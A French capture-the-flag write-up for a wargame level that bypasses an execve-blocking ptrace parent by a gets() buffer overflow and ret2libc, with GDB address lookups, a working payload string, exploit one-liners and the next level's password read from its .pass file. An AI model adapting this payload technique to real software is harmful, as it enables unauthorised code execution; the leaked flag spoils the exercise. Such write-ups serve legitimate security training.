# Level04 - Buffer Overflow + ret2libc

## Code vulnérable

```c
int main(void) {
    char shellcode_buf[128];
    pid_t child_pid;

    child_pid = fork();

    if (child_pid == 0) {
        // Child: trace + read input
        prctl(PR_SET_PDEATHSIG, 1);
        ptrace(PTRACE_TRACEME, 0, 0, 0);
        puts("Give me some shellcode, k");
        gets(shellcode_buf);  // ⚠️ BUFFER OVERFLOW
    } else {
        // Parent: kill child on execve (syscall 11)
        do {
            wait(&wait_status);
            syscall_number = ptrace(PTRACE_PEEKUSER, child_pid, 0x2c, 0);
        } while (syscall_number != 11);
        
        kill(child_pid, SIGKILL);  // Block execve!
    }
    return 0;
}
```

**Vulnérabilité** : `gets()` sans bounds → buffer overflow.  
**Piège** : Parent tue le child si syscall 11 (execve) est appelé → shellcode classique ne marche pas.

---

## Stratégie : Ret2libc

Plutôt que d'exécuter du shellcode, on appelle `system("/bin/sh")` via la libc.

**Payload** :
```
[buffer overflow] + [return address = system()] + [exit()] + ["/bin/sh" pointer]
```

---

## Étape 1 : Trouver l'offset

Utiliser **cyclic pattern** (Image 2) :
- Pattern : `AaA0Aa1Aa2Aa3A...` (200 bytes)
- Register qui crash : `0x41326641`
- Offset trouvé : **156 bytes**

![alt text](image.png)

---

## Étape 2 : Énumérer les addresses

Dans GDB :

```bash
env -i PWD=$PWD gdb /home/users/level04/level04
(gdb) set follow-fork-mode child
(gdb) break main
(gdb) run
(gdb) info function system
0xf7e6aed0  system

(gdb) info function exit
0xf7e5eb70  exit

(gdb) find 0xf7e2c000, 0xf7fcc000, "/bin/sh"
0xf7f897ec
```

**Addresses trouvées** :
- `system()` : `0xf7e6aed0`
- `exit()` : `0xf7e5eb70`
- `"/bin/sh"` : `0xf7f897ec`

---

## Étape 3 : Construire le payload

Stack ROP (little-endian x86) :

```
[156 x 'A'] + [system] + [exit] + [/bin/sh]
```

En hex (little-endian) :
```
A * 156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"
```

Logique :
1. Overflow 156 bytes → overwrite RIP
2. RIP = `system()` → exécute system
3. Arg1 (via stack) = `"/bin/sh"` pointer
4. `exit()` en return pour quitter proprement

---

## Étape 4 : Exploitation

```bash
env -i PWD=$PWD /home/users/level04/level04 << EOF
$(python -c 'print "A" * 156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"')
EOF
```

Ou en one-liner :

```bash
(python -c 'print "A" * 156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"'; cat) | ./level04
```

Shell obtenu → cat flag :

```bash
cat /home/users/level05/.pass
# 3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
```